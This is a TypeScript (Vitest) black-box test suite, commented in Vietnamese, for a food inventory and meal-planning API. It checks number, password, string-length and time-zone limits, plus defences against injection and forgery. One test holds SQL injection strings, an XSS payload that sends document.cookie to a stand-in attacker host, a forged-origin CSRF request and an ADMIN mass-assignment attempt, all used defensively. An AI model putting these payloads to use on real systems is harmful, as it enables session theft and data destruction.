import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import {
  BlackboxHttpClient,
  createBlackboxTestEnv,
  type BlackboxTestEnv
} from './helpers.js';

describe('Black-box Suite 02 — Phân vùng tương đương, Giá trị biên khắc nghiệt & Payload bảo mật', () => {
  let env: BlackboxTestEnv;
  let user: BlackboxHttpClient;
  let admin: BlackboxHttpClient;
  let scopeId: string;
  let tomatoId: string;
  let gConvId: string;
  let pieceConvId: string;

  beforeAll(async () => {
    env = await createBlackboxTestEnv('2026-11-20T02:00:00.000Z');
    admin = new BlackboxHttpClient(env.app, '10.0.2.1');
    await admin.loginAsAdmin();

    user = new BlackboxHttpClient(env.app, '10.0.2.10');
    const reg = await user.registerAndLogin({
      displayName: 'Người kiểm biên',
      username: 'boundary-user',
      email: 'boundary@example.invalid',
      password: 'Valid#Password2026'
    });
    scopeId = reg.personalScopeId;

    const foods = await user.get('/api/v1/catalog/options?kind=FOOD&pageSize=50');
    tomatoId = (foods.body.items as Array<{ id: string; label: string }>).find((f) =>
      f.label.toLowerCase().includes('cà chua')
    )!.id;

    const convs = await user.get('/api/v1/catalog/options?kind=CONVERSION&pageSize=50');
    const convItems = convs.body.items as Array<{
      id: string;
      fromUnitId: string;
      standardUnitId: string;
      dimensionCode: string;
    }>;
    gConvId = convItems.find((c) => c.dimensionCode === 'MASS' && c.fromUnitId === c.standardUnitId)!.id;
    pieceConvId = convItems.find((c) => c.dimensionCode === 'COUNT_PIECE')!.id;
  });

  afterAll(async () => {
    await env?.close();
  });

  it('BB-BV-01: Biên số thập phân 12 vs 13 chữ số lẻ, làm tròn 0.0000004 về 0 khi ghi lô vs làm tròn lên 0.000001 khi tính thiếu, và từ chối số âm/NaN/Infinity/1e-5/tràn', async () => {
    // 1. 12 chữ số lẻ hợp lệ -> làm tròn HALF_UP 6 chữ số lẻ ("1.123456500000" -> "1.123457")
    const ok12Res = await user.post(
      `/api/v1/scopes/${scopeId}/lots`,
      {
        foodId: tomatoId,
        enteredName: 'Cà chua 12 lẻ',
        categoryOverrideId: null,
        quantity: '1.123456500000',
        conversionId: gConvId,
        expiryDate: '2026-11-25',
        storageLocation: 'Ngăn mát',
        confirmExpired: false,
        reasonNote: null
      },
      { idempotencyKey: 'bb-dec-12-ok' }
    );
    expect(ok12Res.status).toBe(201);
    expect(Number(ok12Res.body.lines[0].quantityDelta)).toBeCloseTo(1.123457, 6);
    expect(ok12Res.body.lines[0].quantityDelta).toMatch(/^1\.123457/);

    // 2. 13 chữ số lẻ -> bị từ chối 400 hoặc 422
    const reject13Res = await user.post(
      `/api/v1/scopes/${scopeId}/lots`,
      {
        foodId: tomatoId,
        enteredName: 'Cà chua 13 lẻ',
        categoryOverrideId: null,
        quantity: '1.1234567890123',
        conversionId: gConvId,
        expiryDate: '2026-11-25',
        storageLocation: 'Ngăn mát',
        confirmExpired: false,
        reasonNote: null
      },
      { idempotencyKey: 'bb-dec-13-reject' }
    );
    expect([400, 422]).toContain(reject13Res.status);

    // 3. "0.0000004" khi ghi lô -> HALF_UP 6 số lẻ về 0 -> BẮT BUỘC từ chối 422 (không mất lượng âm thầm!)
    const roundToZeroLot = await user.post(
      `/api/v1/scopes/${scopeId}/lots`,
      {
        foodId: tomatoId,
        enteredName: 'Cà chua 0.0000004',
        categoryOverrideId: null,
        quantity: '0.0000004',
        conversionId: gConvId,
        expiryDate: '2026-11-25',
        storageLocation: 'Ngăn mát',
        confirmExpired: false,
        reasonNote: null
      },
      { idempotencyKey: 'bb-dec-zero-round-lot' }
    );
    expect(roundToZeroLot.status).toBe(422);

    // 4. Các định dạng số bất hợp lệ: âm, 0, NaN, Infinity, scientific notation ("1e-5"), number JSON, tràn NUMERIC(18,6)
    const invalidQuantities: unknown[] = [
      '0',
      '0.000000',
      '-1',
      '-0.000001',
      'NaN',
      'Infinity',
      '-Infinity',
      '1e-5',
      '1E+2',
      '',
      '12.34.56',
      '1000000000000', // 10^12 vượt NUMERIC(18,6) (tối đa 999999999999.999999)
      100
    ];
    for (let idx = 0; idx < invalidQuantities.length; idx++) {
      const badQty = invalidQuantities[idx];
      const res = await user.post(
        `/api/v1/scopes/${scopeId}/lots`,
        {
          foodId: tomatoId,
          enteredName: 'Cà chua biên xấu',
          categoryOverrideId: null,
          quantity: badQty,
          conversionId: gConvId,
          expiryDate: '2026-11-25',
          storageLocation: 'Ngăn mát',
          confirmExpired: false,
          reasonNote: null
        },
        { idempotencyKey: `bb-dec-bad-${idx}` }
      );
      expect([400, 422]).toContain(res.status);
    }

    // 5. Ngược lại, khi tính thiếu kế hoạch (D6 / E1), phần thiếu dương "0.0000004" PHẢI làm tròn LÊN thành "0.000001" (ceilShortage6)!
    // Tạo thực phẩm riêng chưa có tồn kho + công thức thư viện baseServings = "1000000", ingredient = "0.4" g -> 1 khẩu phần cần đúng 0.0000004 g!
    const catsRes = await admin.get('/api/v1/admin/catalog/category?pageSize=10');
    const saffronRes = await admin.post('/api/v1/admin/catalog/food', {
      code: 'SAFFRON_MICRO_BB',
      name: 'Nhụy hoa nghệ tây vi lượng',
      categoryId: catsRes.body.items[0].ref.id,
      storageGuide: null,
      safetyReviewed: true
    });
    expect(saffronRes.status).toBe(201);
    const saffronFoodId = saffronRes.body.ref.id as string;

    const microRecipeRes = await admin.post('/api/v1/admin/recipes', {
      title: 'Trà nghệ tây siêu loãng',
      baseServings: '1000000',
      ingredients: [{ foodId: saffronFoodId, quantity: '0.4', conversionId: gConvId }],
      steps: [{ stepNo: 1, instruction: 'Pha ấm lớn và chia khẩu phần chuẩn.' }],
      ruleTags: []
    });
    expect(microRecipeRes.status).toBe(201);

    const microPlanRes = await user.post(`/api/v1/scopes/${scopeId}/meal-plans`, {
      planType: 'DAY',
      startDate: '2026-11-21',
      endDate: '2026-11-21',
      slots: [
        {
          mealDate: '2026-11-21',
          mealType: 'BREAKFAST',
          dishes: [
            {
              recipeVersionId: microRecipeRes.body.currentRevisionId,
              candidateId: null,
              servings: '1'
            }
          ]
        }
      ]
    });
    expect(microPlanRes.status).toBe(201);

    const reqView = await user.get(
      `/api/v1/scopes/${scopeId}/meal-plans/${microPlanRes.body.planId}/requirements`
    );
    expect(reqView.status).toBe(200);
    expect(reqView.body.lines).toHaveLength(1);
    expect(Number(reqView.body.lines[0].missingQuantity)).toBeGreaterThan(0);
    expect(Number(reqView.body.lines[0].proposedPurchaseQuantity)).toBeCloseTo(0.000001, 8);
    expect(reqView.body.lines[0].proposedPurchaseQuantity).toMatch(/^0\.000001/);
  });

  it('BB-BV-02: Biên mật khẩu 7 / 8 / 72 / 73 byte UTF-8 với ký tự tiếng Việt đa byte & không trim khoảng trắng', async () => {
    const client = new BlackboxHttpClient(env.app, '10.0.2.20');

    // 'ệ' chiếm đúng 3 bytes UTF-8
    const pwd7Bytes = 'abệcd'; // 1+1+3+1+1 = 7 bytes UTF-8 (5 ký tự) -> 422
    expect(Buffer.byteLength(pwd7Bytes, 'utf8')).toBe(7);
    const res7 = await client.post('/api/v1/auth/register', {
      displayName: 'Test 7B',
      username: 'pwd-7bytes',
      email: 'pwd7@example.invalid',
      password: pwd7Bytes,
      confirmPassword: pwd7Bytes
    });
    expect(res7.status).toBe(422);

    const pwd8BytesMulti = 'ệệab'; // 3+3+1+1 = 8 bytes UTF-8 (chỉ 4 ký tự Unicode!) -> 201
    expect(Buffer.byteLength(pwd8BytesMulti, 'utf8')).toBe(8);
    const res8 = await client.post('/api/v1/auth/register', {
      displayName: 'Test 8B UTF8',
      username: 'pwd-8bytes',
      email: 'pwd8@example.invalid',
      password: pwd8BytesMulti,
      confirmPassword: pwd8BytesMulti
    });
    expect(res8.status).toBe(201);

    const pwd72Bytes = 'ệ'.repeat(24); // 24 * 3 = 72 bytes UTF-8 -> 201
    expect(Buffer.byteLength(pwd72Bytes, 'utf8')).toBe(72);
    const res72 = await client.post('/api/v1/auth/register', {
      displayName: 'Test 72B UTF8',
      username: 'pwd-72bytes',
      email: 'pwd72@example.invalid',
      password: pwd72Bytes,
      confirmPassword: pwd72Bytes
    });
    expect(res72.status).toBe(201);

    const pwd73Bytes = 'ệ'.repeat(24) + 'a'; // 73 bytes UTF-8 -> 422
    expect(Buffer.byteLength(pwd73Bytes, 'utf8')).toBe(73);
    const res73 = await client.post('/api/v1/auth/register', {
      displayName: 'Test 73B UTF8',
      username: 'pwd-73bytes',
      email: 'pwd73@example.invalid',
      password: pwd73Bytes,
      confirmPassword: pwd73Bytes
    });
    expect(res73.status).toBe(422);

    // Mật khẩu có khoảng trắng đầu/cuối (" 123456 " = 8 bytes): KHÔNG được trim!
    const untrimmedPwd = ' 123456 ';
    const resSpace = await client.post('/api/v1/auth/register', {
      displayName: 'Test Space Pwd',
      username: 'pwd-spaces',
      email: 'pwdspace@example.invalid',
      password: untrimmedPwd,
      confirmPassword: untrimmedPwd
    });
    expect(resSpace.status).toBe(201);

    const loginTrimmed = await client.post('/api/v1/auth/login', {
      identifier: 'pwd-spaces',
      password: '123456'
    });
    expect(loginTrimmed.status).toBe(401);

    const loginExact = await client.post('/api/v1/auth/login', {
      identifier: 'pwd-spaces',
      password: untrimmedPwd
    });
    expect(loginExact.status).toBe(200);
  });

  it('BB-BV-03: Biên độ dài chuỗi (Name 200/201, Reason 1000/1001, Step 2000/2001) & Idempotency-Key (128/129/non-ASCII)', async () => {
    // Name 200 hợp lệ vs 201 từ chối 422 vs toàn khoảng trắng từ chối 422
    const okName200 = await user.post('/api/v1/groups', { name: 'G'.repeat(200) });
    expect(okName200.status).toBe(201);

    const badName201 = await user.post('/api/v1/groups', { name: 'G'.repeat(201) });
    expect(badName201.status).toBe(422);

    const badWhitespaceName = await user.post('/api/v1/groups', { name: '     ' });
    expect(badWhitespaceName.status).toBe(422);

    // Reason 1000 hợp lệ vs 1001 từ chối 422
    const okReason1000 = await user.post(
      `/api/v1/scopes/${scopeId}/lots`,
      {
        foodId: tomatoId,
        enteredName: 'Cà chua lý do 1000',
        categoryOverrideId: null,
        quantity: '100',
        conversionId: gConvId,
        expiryDate: '2026-11-19',
        storageLocation: 'Ngăn mát',
        confirmExpired: true,
        reasonNote: 'R'.repeat(1000)
      },
      { idempotencyKey: 'bb-reason-1000' }
    );
    expect(okReason1000.status).toBe(201);

    const badReason1001 = await user.post(
      `/api/v1/scopes/${scopeId}/lots`,
      {
        foodId: tomatoId,
        enteredName: 'Cà chua lý do 1001',
        categoryOverrideId: null,
        quantity: '100',
        conversionId: gConvId,
        expiryDate: '2026-11-19',
        storageLocation: 'Ngăn mát',
        confirmExpired: true,
        reasonNote: 'R'.repeat(1001)
      },
      { idempotencyKey: 'bb-reason-1001' }
    );
    expect(badReason1001.status).toBe(422);

    // Bước công thức C10: 2000 ký tự -> 200 vs 2001 ký tự -> 422
    const step2000 = await admin.post('/api/v1/admin/recipes/preview', {
      title: 'Món bước dài 2000',
      baseServings: '2',
      ingredients: [{ foodId: tomatoId, quantity: '200', conversionId: gConvId }],
      steps: [{ stepNo: 1, instruction: 'S'.repeat(2000) }],
      ruleTags: []
    });
    expect(step2000.status).toBe(200);

    const step2001 = await admin.post('/api/v1/admin/recipes/preview', {
      title: 'Món bước dài 2001',
      baseServings: '2',
      ingredients: [{ foodId: tomatoId, quantity: '200', conversionId: gConvId }],
      steps: [{ stepNo: 1, instruction: 'S'.repeat(2001) }],
      ruleTags: []
    });
    expect(step2001.status).toBe(422);

    // Idempotency-Key: 128 ASCII hợp lệ -> 201; 129 ký tự / rỗng / khoảng trắng / non-printable hoặc Latin-1 ngoài ASCII -> 400 MALFORMED_REQUEST
    const key128 = await user.post(
      `/api/v1/scopes/${scopeId}/lots`,
      {
        foodId: tomatoId,
        enteredName: 'Cà chua key 128',
        categoryOverrideId: null,
        quantity: '50',
        conversionId: gConvId,
        expiryDate: '2026-11-25',
        storageLocation: 'Ngăn mát',
        confirmExpired: false,
        reasonNote: null
      },
      { idempotencyKey: 'k'.repeat(128) }
    );
    expect(key128.status).toBe(201);

    for (const badKey of ['k'.repeat(129), '', '   ', 'key\u00e9-latin1', 'key\twith-tab']) {
      const badKeyRes = await user.post(
        `/api/v1/scopes/${scopeId}/lots`,
        {
          foodId: tomatoId,
          enteredName: 'Cà chua key xấu',
          categoryOverrideId: null,
          quantity: '50',
          conversionId: gConvId,
          expiryDate: '2026-11-25',
          storageLocation: 'Ngăn mát',
          confirmExpired: false,
          reasonNote: null
        },
        { idempotencyKey: badKey }
      );
      expect(badKeyRes.status).toBe(400);
      expect(badKeyRes.body.code).toBe('MALFORMED_REQUEST');
    }
  });

  it('BB-BV-04: Ranh giới múi giờ Asia/Ho_Chi_Minh 23:59 (16:59Z) <-> 00:01 (17:01Z) và biên kỳ 7/8 ngày & 31/32 ngày', async () => {
    const tzUser = new BlackboxHttpClient(env.app, '10.0.2.30');
    const tzReg = await tzUser.registerAndLogin({
      displayName: 'Người kiểm múi giờ',
      username: 'tz-boundary-user',
      email: 'tz@example.invalid',
      password: 'Valid#Password2026'
    });
    const tzScope = tzReg.personalScopeId;

    try {
      // Đặt đồng hồ đúng 2026-11-20T16:59:00Z = 2026-11-20 23:59:00 giờ Việt Nam (vẫn là ngày 20/11 tại VN!)
      env.clock.setNow('2026-11-20T16:59:00.000Z');

      const listRes = await tzUser.post(`/api/v1/scopes/${tzScope}/shopping-lists`, {
        name: 'Chợ khuya 23h59 VN',
        periodType: 'DAY',
        startDate: '2026-11-20',
        endDate: '2026-11-20',
        items: [
          {
            foodId: tomatoId,
            enteredName: 'Cà chua ranh giới nửa đêm',
            categoryOverrideId: null,
            quantity: '400',
            conversionId: gConvId
          }
        ]
      });
      expect(listRes.status).toBe(201);
      const listView = (await tzUser.get(`/api/v1/scopes/${tzScope}/shopping-lists/${listRes.body.listId}`)).body;
      const item = listView.items[0];

      // Mua một phần 200g với hạn 2026-11-20 lúc 23:59 ngày 20/11 VN -> PHẢI ĐƯỢC PHÉP (expiryDate == businessDate)
      const buyAt2359 = await tzUser.post(
        `/api/v1/scopes/${tzScope}/shopping-lists/${listRes.body.listId}/purchases`,
        {
          expectedListVersion: listView.version,
          itemId: item.itemId,
          expectedItemVersion: item.version,
          actualQuantity: '200',
          conversionId: gConvId,
          expiryDate: '2026-11-20',
          storageLocation: 'Ngăn mát',
          confirmExcess: false,
          confirmed: true
        },
        { idempotencyKey: 'bb-tz-buy-2359' }
      );
      expect(buyAt2359.status).toBe(201);
      const lot20Id = buyAt2359.body.lines[0].lotId as string;

      // Kiểm tra I02 getLot & I01 listLots lúc 23:59 VN: businessDate = 2026-11-20, state = EXPIRING (còn 0 ngày), I06 dùng được!
      const getLotAt2359 = await tzUser.get(`/api/v1/scopes/${tzScope}/lots/${lot20Id}`);
      expect(getLotAt2359.status).toBe(200);
      expect(getLotAt2359.body.businessDate).toBe('2026-11-20');
      expect(getLotAt2359.body.state).toBe('EXPIRING');

      const listLotsAt2359 = await tzUser.get(`/api/v1/scopes/${tzScope}/lots?state=EXPIRING`);
      expect(listLotsAt2359.status).toBe(200);
      expect(
        (listLotsAt2359.body.items as Array<{ lotId: string }>).some((l) => l.lotId === lot20Id)
      ).toBe(true);

      const usePreviewAt2359 = await tzUser.post(`/api/v1/scopes/${tzScope}/use-preview`, {
        needs: [{ foodId: tomatoId, quantity: '100', conversionId: gConvId }]
      });
      expect(usePreviewAt2359.status).toBe(200);
      expect(usePreviewAt2359.body.allocations).toHaveLength(1);

      // Nhảy đồng hồ đúng 2 phút sang 2026-11-20T17:01:00Z = 2026-11-21 00:01:00 giờ Việt Nam (cùng ngày UTC 20/11, nhưng VN đã sang 21/11!)
      env.clock.setNow('2026-11-20T17:01:00.000Z');

      // 1) I02 & I01 phải thấy ngay businessDate = 2026-11-21 và state = EXPIRED!
      const getLotAt0001 = await tzUser.get(`/api/v1/scopes/${tzScope}/lots/${lot20Id}`);
      expect(getLotAt0001.status).toBe(200);
      expect(getLotAt0001.body.businessDate).toBe('2026-11-21');
      expect(getLotAt0001.body.state).toBe('EXPIRED');

      const listLotsExpiredAt0001 = await tzUser.get(`/api/v1/scopes/${tzScope}/lots?state=EXPIRED`);
      expect(listLotsExpiredAt0001.status).toBe(200);
      expect(
        (listLotsExpiredAt0001.body.items as Array<{ lotId: string }>).some((l) => l.lotId === lot20Id)
      ).toBe(true);

      // 2) Mua phần còn lại với hạn 2026-11-20 lúc 00:01 ngày 21/11 VN -> PHẢI BỊ CHẶN 422 (hạn quá khứ!)
      const listAfterMidnight = (await tzUser.get(`/api/v1/scopes/${tzScope}/shopping-lists/${listRes.body.listId}`)).body;
      const openItem = listAfterMidnight.items.find((i: { purchaseState: string }) => i.purchaseState === 'UNPURCHASED');
      const buyAt0001Expired = await tzUser.post(
        `/api/v1/scopes/${tzScope}/shopping-lists/${listRes.body.listId}/purchases`,
        {
          expectedListVersion: listAfterMidnight.version,
          itemId: openItem.itemId,
          expectedItemVersion: openItem.version,
          actualQuantity: '200',
          conversionId: gConvId,
          expiryDate: '2026-11-20',
          storageLocation: 'Ngăn mát',
          confirmExcess: false,
          confirmed: true
        },
        { idempotencyKey: 'bb-tz-buy-0001-past' }
      );
      expect(buyAt0001Expired.status).toBe(422);

      // Mua với hạn 2026-11-21 lúc 00:01 ngày 21/11 VN -> thành công 201, thuộc bucket ngày 2026-11-21 trên báo cáo F1!
      const buyAt0001Today = await tzUser.post(
        `/api/v1/scopes/${tzScope}/shopping-lists/${listRes.body.listId}/purchases`,
        {
          expectedListVersion: listAfterMidnight.version,
          itemId: openItem.itemId,
          expectedItemVersion: openItem.version,
          actualQuantity: '150',
          conversionId: gConvId,
          expiryDate: '2026-11-25',
          storageLocation: 'Ngăn mát',
          confirmExcess: false,
          confirmed: true
        },
        { idempotencyKey: 'bb-tz-buy-0001-valid' }
      );
      expect(buyAt0001Today.status).toBe(201);

      // 3) Báo cáo F1 bucket DAY tách chính xác giao dịch lúc 16:59Z (ngày 20/11 VN: 200g) vs 17:01Z (ngày 21/11 VN: 150g), và overdueStillInStock chứa lot20Id!
      const reportTz = await tzUser.get(
        `/api/v1/scopes/${tzScope}/reports/food?fromDate=2026-11-20&toDate=2026-11-21&bucket=DAY`
      );
      expect(reportTz.status).toBe(200);
      const day20Purchase = (reportTz.body.purchases as Array<{ periodStart: string; quantity: string }>).find(
        (b) => b.periodStart === '2026-11-20'
      );
      const day21Purchase = (reportTz.body.purchases as Array<{ periodStart: string; quantity: string }>).find(
        (b) => b.periodStart === '2026-11-21'
      );
      expect(Number(day20Purchase?.quantity)).toBeCloseTo(200, 6);
      expect(Number(day21Purchase?.quantity)).toBeCloseTo(150, 6);
      expect(
        (reportTz.body.overdueStillInStock as Array<{ lotId: string }>).some((o) => o.lotId === lot20Id)
      ).toBe(true);

      // 4) Biên kỳ danh sách/kế hoạch: WEEK 7 ngày (20->26/11) -> 201; WEEK 8 ngày (20->27/11) -> 422; DAY lệch ngày -> 422
      const week7Res = await tzUser.post(`/api/v1/scopes/${tzScope}/shopping-lists`, {
        name: 'Tuần 7 ngày hợp lệ',
        periodType: 'WEEK',
        startDate: '2026-11-20',
        endDate: '2026-11-26',
        items: [{ foodId: tomatoId, enteredName: 'Cà chua', categoryOverrideId: null, quantity: '100', conversionId: gConvId }]
      });
      expect(week7Res.status).toBe(201);

      const week8Res = await tzUser.post(`/api/v1/scopes/${tzScope}/shopping-lists`, {
        name: 'Tuần 8 ngày quá biên',
        periodType: 'WEEK',
        startDate: '2026-11-20',
        endDate: '2026-11-27',
        items: [{ foodId: tomatoId, enteredName: 'Cà chua', categoryOverrideId: null, quantity: '100', conversionId: gConvId }]
      });
      expect(week8Res.status).toBe(422);

      const dayMismatchRes = await tzUser.post(`/api/v1/scopes/${tzScope}/shopping-lists`, {
        name: 'Ngày nhưng 2 ngày',
        periodType: 'DAY',
        startDate: '2026-11-20',
        endDate: '2026-11-21',
        items: [{ foodId: tomatoId, enteredName: 'Cà chua', categoryOverrideId: null, quantity: '100', conversionId: gConvId }]
      });
      expect(dayMismatchRes.status).toBe(422);

      // 5) Biên khoảng giám sát O01: 31 ngày -> 200; 32 ngày -> 422; from >= to -> 422
      const mon31 = await admin.get(
        '/api/v1/admin/monitoring/dashboard?from=2026-10-20T00:00:00Z&to=2026-11-20T00:00:00Z'
      );
      expect(mon31.status).toBe(200);

      const mon32 = await admin.get(
        '/api/v1/admin/monitoring/dashboard?from=2026-10-19T00:00:00Z&to=2026-11-20T00:00:00Z'
      );
      expect(mon32.status).toBe(422);

      // Báo cáo F1: fromDate > toDate -> 422; báo cáo 1 năm (PF-05) -> 200
      const repReversed = await tzUser.get(
        `/api/v1/scopes/${tzScope}/reports/food?fromDate=2026-11-25&toDate=2026-11-20`
      );
      expect(repReversed.status).toBe(422);

      const repYear = await tzUser.get(
        `/api/v1/scopes/${tzScope}/reports/food?fromDate=2026-01-01&toDate=2026-12-31&bucket=MONTH`
      );
      expect(repYear.status).toBe(200);
    } finally {
      env.clock.setNow('2026-11-20T02:00:00.000Z');
    }
  });

  it('BB-BV-05: Tìm kiếm không dấu tiếng Việt (cả đ/Đ, NFC/NFD) & chống SQLi / XSS / CSRF / trường JSON lạ', async () => {
    // Tạo thực phẩm có chữ Đ/đ ("Đậu đũa Đà Lạt")
    const catsRes = await admin.get('/api/v1/admin/catalog/category?pageSize=10');
    const createBean = await admin.post('/api/v1/admin/catalog/food', {
      code: 'DAU_DUA_DALAT_BB',
      name: 'Đậu đũa Đà Lạt',
      categoryId: catsRes.body.items[0].ref.id,
      storageGuide: null,
      safetyReviewed: true
    });
    expect(createBean.status).toBe(201);

    // Tìm bằng không dấu "dau dua da lat" và hoa/thường và NFD trên K01
    for (const query of ['dau dua', 'DAU DUA DA LAT', 'đậu đũa', 'Đa\u0300 La\u0323t']) {
      const k01Res = await user.get(
        `/api/v1/catalog/options?kind=FOOD&q=${encodeURIComponent(query)}`
      );
      expect(k01Res.status).toBe(200);
      expect(
        (k01Res.body.items as Array<{ id: string }>).some(
          (item) => item.id === createBean.body.ref.id
        )
      ).toBe(true);
    }

    // Payload SQLi & ký tự wildcard LIKE (% / _)
    for (const sqli of ["' OR 1=1 --", "'; DROP TABLE account; --", '100%_\\']) {
      const k01Sqli = await user.get(
        `/api/v1/catalog/options?kind=FOOD&q=${encodeURIComponent(sqli)}`
      );
      expect(k01Sqli.status).toBe(200);
      expect(Array.isArray(k01Sqli.body.items)).toBe(true);

      const i01Sqli = await user.get(
        `/api/v1/scopes/${scopeId}/lots?q=${encodeURIComponent(sqli)}`
      );
      expect(i01Sqli.status).toBe(200);
    }

    // Payload XSS trong enteredName -> lưu an toàn dưới dạng dữ liệu văn bản, trả về application/json + nosniff
    const xssPayload = '<img src=x onerror="fetch(\'https://attacker.invalid/\'+document.cookie)">';
    const xssListRes = await user.post(`/api/v1/scopes/${scopeId}/shopping-lists`, {
      name: 'Danh sách kiểm XSS',
      periodType: 'DAY',
      startDate: '2026-11-20',
      endDate: '2026-11-20',
      items: [
        {
          foodId: null,
          enteredName: xssPayload,
          categoryOverrideId: null,
          quantity: '1',
          conversionId: pieceConvId
        }
      ]
    });
    expect(xssListRes.status).toBe(201);
    const xssGet = await user.get(
      `/api/v1/scopes/${scopeId}/shopping-lists/${xssListRes.body.listId}`
    );
    expect(xssGet.status).toBe(200);
    expect(xssGet.headers['content-type']).toMatch(/application\/json/);
    expect(xssGet.headers['x-content-type-options']).toBe('nosniff');
    expect(xssGet.body.items[0].enteredName).toBe(xssPayload);

    // Gửi POST có phiên nhưng thiếu X-CSRF-Token hoặc sai Origin -> 403 FORBIDDEN
    const noCsrfRes = await user.post(
      '/api/v1/groups',
      { name: 'Nhóm thiếu CSRF' },
      { omitCsrf: true }
    );
    expect(noCsrfRes.status).toBe(403);

    const evilOriginRes = await user.post(
      '/api/v1/groups',
      { name: 'Nhóm sai Origin' },
      { origin: 'https://evil.example.org' }
    );
    expect(evilOriginRes.status).toBe(403);

    // Gửi đăng ký có gài thêm systemRole: 'ADMIN' (mass-assignment / trường không khai báo) -> từ chối 400/422 hoặc tuyệt đối không tạo ADMIN
    const spoofAdminRes = await user.post('/api/v1/auth/register', {
      displayName: 'Hacker Admin',
      username: 'hacker-admin',
      email: 'hacker@example.invalid',
      password: 'Valid#Password2026',
      confirmPassword: 'Valid#Password2026',
      role: 'ADMIN',
      systemRole: 'ADMIN'
    });
    expect([400, 422]).toContain(spoofAdminRes.status);
  });
});
